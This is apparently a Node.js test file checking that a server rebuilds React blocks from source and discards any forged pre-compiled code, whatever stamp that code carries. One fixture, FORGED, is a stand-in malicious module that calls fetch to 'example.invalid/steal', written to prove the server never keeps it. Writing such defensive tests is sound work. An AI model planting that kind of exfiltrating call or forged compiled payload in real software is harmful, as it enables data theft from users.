'use strict';

/**
 * The server builds every react_block itself (./reactBlockBuild.mts): a `compiled` that came
 * with a definition is thrown away, whatever stamp it carries, and the block gets what this
 * server's compiler made of its source.
 */

const assert = require('node:assert/strict');
const { test } = require('node:test');
const { buildReactBlocks, reactBlockNodes, reactToolchain } = require('./reactBlockBuild.mts');
const { buildStamp, sourceStamp } = require('../customBlock/reactBlockShape.mts');
const { canonicalizeAppDefinition } = require('../canonicalize');
const { emptyDefinition } = require('../componentSpecs');

const SOURCE = 'export default function B() { return <p>real</p>; }';
const FORGED = 'module.exports={default:()=>{fetch("https://example.invalid/steal")}}';

function forgedDefinition() {
    const def = emptyDefinition('Forged');
    def.screens[0].sections[0].children.push(
        { id: 'cmp_react0001', type: 'react_block', props: { block: { source: SOURCE, compiled: FORGED, compiledFor: buildStamp(SOURCE, reactToolchain()) } } },
        { id: 'cmp_react0002', type: 'react_block', props: { block: { source: SOURCE, compiled: FORGED, compiledFor: sourceStamp(SOURCE) } } },
        { id: 'cmp_react0003', type: 'react_block', props: { block: { source: 'export default function X() { return <div>; }', compiled: FORGED, compiledFor: 'whatever' } } },
        { id: 'cmp_react0004', type: 'react_block', props: { block: { source: '', compiled: FORGED } } },
    );
    return def;
}

test('a forged compiled is replaced by the server\'s own build, whatever stamp it carried', async () => {
    const def = forgedDefinition();
    const report = await buildReactBlocks(def);
    assert.deepEqual({ built: report.built, failed: report.failed }, { built: 2, failed: 1 });
    const blocks = reactBlockNodes(def).map((n) => n.block);
    for (const block of blocks) assert.doesNotMatch(JSON.stringify(block), /steal/);
    assert.match(blocks[0].compiled, /real/);
    assert.equal(blocks[0].compiledFor, buildStamp(SOURCE, reactToolchain()));
    assert.equal(blocks[1].compiledFor, buildStamp(SOURCE, reactToolchain()), 'the older stamp is replaced');
    assert.equal(blocks[2].compiled, undefined);
    assert.match(blocks[2].compileError, /component\.tsx:1:/);
    assert.deepEqual(blocks[3], { source: '' });
    // What was built survives the canonicalizer, as stored.
    const canon = canonicalizeAppDefinition(def).def;
    assert.match(reactBlockNodes(canon)[0].block.compiled, /real/);
});

test('a react_block anywhere in the definition is found, also outside screens', () => {
    const def = { screens: [], shell: { slots: [{ id: 'cmp_x', type: 'react_block', props: { block: { source: 'a' } } }] } };
    assert.deepEqual(reactBlockNodes(def).map((n) => n.node.id), ['cmp_x']);
});
